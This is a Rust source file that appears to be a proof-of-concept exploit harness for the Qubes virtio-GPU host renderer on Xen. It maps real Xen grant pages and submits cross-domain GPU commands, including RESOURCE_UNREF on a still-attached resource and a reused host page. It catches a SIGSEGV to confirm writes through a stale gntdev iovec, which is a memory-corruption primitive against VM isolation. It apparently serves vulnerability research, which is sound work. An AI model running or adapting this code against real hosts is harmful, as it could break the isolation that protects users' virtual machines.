use std::{fs, os::unix::net::UnixStream, slice};

use qubes_virtgpu_host::{renderer::Renderer, GpuConfigBuilder};
use vhost::vhost_user::Backend;
use vhost_user_backend::{VringRwLock, VringT};
use vm_memory::{
    guest_memory::FileOffset, GuestAddress, GuestMemoryAtomic, GuestMemoryMmap, GuestRegionMmap,
    MmapRange, MmapRegion, MmapXenFlags,
};

const XEN_GRANT_ADDR_OFF: u64 = 1 << 63;
const CAPSET_CROSS_DOMAIN: u32 = 5;
const BLOB_MEM_GUEST: u32 = 1;
const BLOB_FLAG_USE_MAPPABLE: u32 = 1;
const DRM_FORMAT_ARGB8888: u32 = 0x3432_5241;

unsafe extern "C" {
    fn exp_u35_gntalloc_one(
        domid: u16,
        out_gref: *mut u32,
        out_va: *mut *mut libc::c_void,
        out_fd: *mut libc::c_int,
        out_index: *mut u64,
    ) -> libc::c_int;
    fn exp_u35_gntdealloc_one(fd: libc::c_int, va: *mut libc::c_void, index: u64);
}

extern "C" fn on_segv(_sig: libc::c_int, info: *mut libc::siginfo_t, _ctx: *mut libc::c_void) {
    let addr = unsafe { (*info).si_addr() } as usize;
    let msg = format!("RESULT: SIGSEGV writing through stale Xen gntdev iovec, fault_addr={addr:#x}\n");
    unsafe {
        libc::write(1, msg.as_ptr().cast(), msg.len());
        libc::_exit(139);
    }
}

fn install_segv_handler() {
    unsafe {
        let mut sa: libc::sigaction = std::mem::zeroed();
        let h: extern "C" fn(libc::c_int, *mut libc::siginfo_t, *mut libc::c_void) = on_segv;
        sa.sa_sigaction = h as usize;
        sa.sa_flags = libc::SA_SIGINFO;
        libc::sigaction(libc::SIGSEGV, &sa, std::ptr::null_mut());
        libc::sigaction(libc::SIGBUS, &sa, std::ptr::null_mut());
    }
}

fn cmd(kind: u8, size: u16, body: &[u32]) -> Vec<u8> {
    let s = size.to_le_bytes();
    let mut v = vec![kind, 0, s[0], s[1], 0, 0, 0, 0];
    for w in body {
        v.extend_from_slice(&w.to_le_bytes());
    }
    v
}

fn main() {
    install_segv_handler();
    let domid: u16 = std::env::args()
        .nth(1)
        .expect("usage: xen-iovec-live <self_domid> <plain|reuse|unref>")
        .parse()
        .expect("domid u16");
    let mode = std::env::args().nth(2).unwrap_or_else(|| "plain".into());
    let remote_gref: Option<u32> = std::env::args().nth(3).map(|g| g.parse().expect("gref u32"));

    let mut gref: u32 = 0;
    let mut gva: *mut libc::c_void = std::ptr::null_mut();
    let mut gfd: libc::c_int = -1;
    let mut gidx: u64 = 0;
    if let Some(g) = remote_gref {
        gref = g;
        println!("[real-xen] mapping grant ref={gref} offered by remote domid={domid} (two-domain mode)");
    } else {
        let rc = unsafe { exp_u35_gntalloc_one(domid, &mut gref, &mut gva, &mut gfd, &mut gidx) };
        assert_eq!(rc, 0, "exp_u35_gntalloc_one failed");
        println!("[real-xen] allocated real grant ref={gref} for domid={domid} via /dev/xen/gntalloc (backing_va={gva:p})");
    }

    let gntdev = fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open("/dev/xen/gntdev")
        .expect("open /dev/xen/gntdev");
    let region_pages = (gref as usize) + 16;
    let flags = MmapXenFlags::GRANT.bits() | MmapXenFlags::NO_ADVANCE_MAP.bits();
    let range = MmapRange::new(
        region_pages * 4096,
        Some(FileOffset::new(gntdev, 0)),
        GuestAddress(XEN_GRANT_ADDR_OFF),
        flags,
        u32::from(domid),
    );
    let region = MmapRegion::from_range(range).expect("MmapRegion::from_range");
    let region = GuestRegionMmap::new(region, GuestAddress(XEN_GRANT_ADDR_OFF)).unwrap();
    let mem = GuestMemoryMmap::from_regions(vec![region]).unwrap();

    let vring = VringRwLock::new(GuestMemoryAtomic::new(mem.clone()), 256).unwrap();
    let (backend_sock, _peer) = UnixStream::pair().unwrap();
    let config = GpuConfigBuilder::default().build().unwrap();
    let mut renderer = Renderer::new(&vring, &config, Backend::from_stream(backend_sock));

    renderer
        .create_context(1, CAPSET_CROSS_DOMAIN, Some("exp-u35-live"))
        .unwrap();
    let ring = GuestAddress(XEN_GRANT_ADDR_OFF + u64::from(gref) * 4096);
    renderer
        .resource_create_blob(
            0,
            1,
            0,
            4096,
            BLOB_MEM_GUEST,
            BLOB_FLAG_USE_MAPPABLE,
            vec![(ring, 4096)],
            &mem,
        )
        .unwrap();
    renderer.context_attach_resource(1, 1).unwrap();
    println!("[real-xen] ring blob created on GRANT|NO_ADVANCE_MAP region and attached to context 1");

    let reused = if mode == "reuse" {
        let p = unsafe {
            libc::mmap(
                std::ptr::null_mut(),
                4096,
                libc::PROT_READ | libc::PROT_WRITE,
                libc::MAP_PRIVATE | libc::MAP_ANONYMOUS,
                -1,
                0,
            )
        };
        println!("[real-xen] unrelated host anonymous mmap placed at {p:p}");
        Some(p.cast::<u32>())
    } else {
        None
    };

    let mut init = cmd(1, 36, &[1, 0, 0]);
    init.resize(36, 0);
    renderer.submit_command(1, &mut init, &[]).unwrap();

    if mode == "unref" {
        let r = renderer.unref_resource(1);
        println!("[real-xen] RESOURCE_UNREF while still attached to context 1: ok={}", r.is_ok());
    }

    let mut query = cmd(2, 24, &[64, 64, DRM_FORMAT_ARGB8888, 0]);
    let r = renderer.submit_command(1, &mut query, &[]);
    println!("[real-xen] GET_IMAGE_REQUIREMENTS submit_ok={}", r.is_ok());

    if !gva.is_null() {
        let page = unsafe { slice::from_raw_parts(gva.cast::<u8>(), 4096) };
        let stride0 = u32::from_le_bytes(page[0..4].try_into().unwrap());
        let size = u64::from_le_bytes(page[40..48].try_into().unwrap());
        println!("RESULT: real Xen granted page: strides[0]={stride0} size={size}");
    } else {
        println!("[real-xen] the granting domain reads its own page back");
    }
    if let Some(p) = reused {
        let host_word = unsafe { p.read_volatile() };
        println!("RESULT: unrelated host anonymous page first_word={host_word}");
        unsafe { libc::munmap(p.cast(), 4096) };
    }

    drop(renderer);
    if !gva.is_null() {
        unsafe { exp_u35_gntdealloc_one(gfd, gva, gidx) };
    }
}
